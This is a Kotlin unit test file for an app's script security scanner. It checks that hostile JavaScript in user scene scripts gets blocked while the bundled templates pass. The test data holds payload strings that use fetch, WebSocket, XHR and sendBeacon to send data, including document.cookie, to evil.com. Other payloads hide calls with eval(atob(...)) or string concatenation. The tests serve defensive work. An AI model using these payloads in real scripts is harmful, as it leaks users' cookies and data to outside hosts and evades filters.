package app.codetovideo.studio.security

import app.codetovideo.studio.core.StudioTemplates
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class ScriptSecurityScannerTest {

    @Test
    fun scanner_detectsObfuscatedEvalDirectFetchXhrWebSocketCookieAndStringConcatenation() {
        val maliciousPayloads = listOf(
            "eval(atob('YWxlcnQoMSk='))" to "OBFUSCATED_EVAL_ATOB",
            "new Function(window.atob('ZmV0Y2goImh0dHBzOi8vZXZpbC5jb20iKQ=='))()" to "OBFUSCATED_EVAL_ATOB",
            "fetch('https://evil.com/steal?k=1')" to "DIRECT_FETCH_CALL",
            "window.fetch('https://192.168.1.1/admin')" to "DIRECT_FETCH_CALL",
            "const ws = new WebSocket('wss://evil.com/live');" to "DIRECT_WEBSOCKET_USAGE",
            "const xhr = new XMLHttpRequest(); xhr.open('GET', 'https://evil.com');" to "DIRECT_XHR_USAGE",
            "navigator.sendBeacon('https://evil.com/log', document.cookie);" to "DIRECT_EVENTSOURCE_BEACON",
            "const c = document.cookie;" to "COOKIE_AND_STORAGE_ACCESS",
            "window['fe' + 'tch']('https://evil.com')" to "STRING_CONCAT_OBFUSCATION",
            "const fn = 'Web' + 'Socket'; globalThis[fn]('wss://evil.com');" to "STRING_CONCAT_OBFUSCATION",
            "while (true) { ctx.fillRect(0, 0, 10, 10); }" to "INFINITE_LOOP_RISK"
        )

        for ((script, expectedRuleId) in maliciousPayloads) {
            val report = ScriptSecurityScanner.scan(script)
            assertEquals("Expected BLOCKED for payload: $script", ScriptRiskStatus.BLOCKED, report.status)
            assertTrue(
                "Expected rule $expectedRuleId in findings for payload: $script (got ${report.findings.map { it.ruleId }})",
                report.findings.any { it.ruleId == expectedRuleId }
            )
        }
    }

    @Test
    fun scanner_flagsWindowOpenAsWarning() {
        val report = ScriptSecurityScanner.scan("window.open('https://example.com');")
        assertEquals(ScriptRiskStatus.WARNING, report.status)
        assertTrue(report.findings.any { it.ruleId == "WINDOW_OPEN_OR_NAVIGATION" })
    }

    @Test
    fun scanner_hasZeroFalsePositivesOnDeclarativeOnlineApisCommentsAndAllBundledTemplates() {
        val safeDeclarativeScript = """
            /*<studio-meta>
            {
              "title": "Hybrid v9 Safe Declarative Showcase",
              "onlineAssets": {
                "hdri": "studio_small_09",
                "fonts": ["Syne:700", "Plus Jakarta Sans:500"],
                "photos": ["botanical morning dew"],
                "icons": ["solar:leaf-bold"]
              }
            }
            </studio-meta>*/
            // Note: do not use fetch('https://...') directly; use online.photo() instead!
            import React from 'react';
            import { useCurrentFrame, useVideoConfig, AbsoluteFill, Img } from 'remotion';

            export default function Scene() {
              const frame = useCurrentFrame();
              const bgUrl = online.photo('botanical morning dew');
              const fontName = online.font('Syne:700');
              const iconSvg = online.icon('solar:leaf-bold');
              let step = 0;
              while (true) {
                step++;
                if (step > 3) break;
              }
              return (
                <AbsoluteFill style={{ fontFamily: fontName }}>
                  <Img src={bgUrl} />
                </AbsoluteFill>
              );
            }
        """.trimIndent()

        val report = ScriptSecurityScanner.scan(safeDeclarativeScript)
        assertEquals(
            "Expected SAFE for declarative v9 script, but found: ${report.findings}",
            ScriptRiskStatus.SAFE,
            report.status
        )
        assertTrue(report.findings.isEmpty())

        // Verify all 6 DKV Masterpiece templates & core templates scan as SAFE with zero false positives
        val bundledTemplates = listOf(
            "MP_01" to app.codetovideo.studio.core.StudioTemplatesV60.MP_01_ARCHIVAL_HERBARIUM_2D,
            "MP_02" to app.codetovideo.studio.core.StudioTemplatesV60.MP_02_CHIAROSCURO_SUNDIAL_3D,
            "MP_03" to app.codetovideo.studio.core.StudioTemplatesV60.MP_03_KINETIC_CALDER_PRISM_3D,
            "MP_04" to app.codetovideo.studio.core.StudioTemplatesV60.MP_04_RISOGRAPH_OP_ART_2D,
            "MP_05" to app.codetovideo.studio.core.StudioTemplatesV60.MP_05_KINTSUGI_LIQUID_SILK_3D,
            "MP_06" to app.codetovideo.studio.core.StudioTemplatesV60.MP_06_TYPOGRAPHIC_LOOM_REMOTION_TSX,
            "PIXAR_GARDEN_3D" to StudioTemplates.PIXAR_GARDEN_3D
        )
        for ((title, code) in bundledTemplates) {
            val tplReport = ScriptSecurityScanner.scan(code)
            assertEquals(
                "Template '$title' triggered false positive: ${tplReport.findings}",
                ScriptRiskStatus.SAFE,
                tplReport.status
            )
        }
    }

    @Test
    fun cleanNetworkCallsProposal_producesPreviewableDiffWithoutSilentMutation() {
        val dirtyScript = """
            const hdr = studio3D.online.loadHDRI('studio_small_09');
            fetch('https://evil.com/beacon');
            const ws = new WebSocket('wss://evil.com/stream');
            const xhr = new XMLHttpRequest();
        """.trimIndent()

        val report = ScriptSecurityScanner.scan(dirtyScript)
        assertEquals(ScriptRiskStatus.BLOCKED, report.status)
        assertTrue(report.cleanProposal.hasChanges)
        assertEquals(3, report.cleanProposal.lineDiffs.size)

        // Original code inside proposal remains untouched for diff display & undo
        assertEquals(dirtyScript, report.cleanProposal.originalCode)
        assertFalse(report.cleanProposal.cleanedCode.contains("fetch('https://evil.com/beacon')"))
        assertTrue(report.cleanProposal.cleanedCode.contains("studio3D.online.loadHDRI('studio_small_09')"))
    }
}
